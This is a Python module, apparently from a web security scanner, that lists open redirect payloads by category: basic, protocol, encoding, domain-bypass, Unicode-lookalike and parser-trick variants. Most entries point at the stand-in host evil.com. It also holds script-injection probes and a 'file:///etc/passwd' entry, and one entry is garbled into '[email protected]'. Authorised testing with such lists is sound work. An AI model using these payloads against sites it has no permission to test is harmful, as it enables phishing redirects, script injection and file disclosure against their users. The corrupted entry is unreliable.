"""Open Redirect Standard Payloads"""
from typing import List

BASIC: List[str] = [
    "https://evil.com", "http://evil.com", "//evil.com",
    "///evil.com", "////evil.com", "/\\evil.com",
    "\\/\\/evil.com", "\\\\evil.com",
]

PROTOCOL: List[str] = [
    "javascript:alert(1)", "javascript:alert(document.domain)",
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "vbscript:msgbox(1)",
    "file:///etc/passwd",
]

URL_ENCODING: List[str] = [
    "%2f%2fevil.com", "%2F%2Fevil.com",
    "%252f%252fevil.com", "%252F%252Fevil.com",
    "https:%2f%2fevil.com", "https:%252f%252fevil.com",
    "//evil%00.com", "//evil.com%00",
    "//evil.com%0d%0a", "//evil.com%23",
    "%68%74%74%70%3a%2f%2fevil.com",  # http://evil.com encoded
]

DOMAIN_BYPASS: List[str] = [
    "https://trusted.com@evil.com",
    "https://trusted.com%40evil.com",
    "https://trusted.com:password@evil.com",
    "https://evil.com#trusted.com",
    "https://evil.com?trusted.com",
    "https://evil.com/trusted.com",
    "https://trusted.com.evil.com",
    "https://evil.com\\trusted.com",
    "//trusted.com@evil.com",
    "//evil.com%2f%2f@trusted.com",
    "//google.com%2f@evil.com",
]

UNICODE: List[str] = [
    "//evil。com", "//evil%E3%80%82com",  # fullwidth dot
    "//ⓔⓥⓘⓛ.com",  # circled letters
    "//еvіl.com",  # cyrillic lookalikes
    "//evil%E2%80%8B.com",  # zero-width space
]

PARSER_TRICKS: List[str] = [
    "https:evil.com", "https:/evil.com",
    "https:\\\\evil.com", "https:\\/evil.com",
    "///\\evil.com", "////\\evil.com",
    "http://[email protected]",
]

def get_all_payloads() -> List[str]:
    return BASIC + PROTOCOL + URL_ENCODING + DOMAIN_BYPASS + UNICODE + PARSER_TRICKS

__all__ = ['BASIC', 'PROTOCOL', 'URL_ENCODING', 'DOMAIN_BYPASS', 'UNICODE', 'PARSER_TRICKS', 'get_all_payloads']
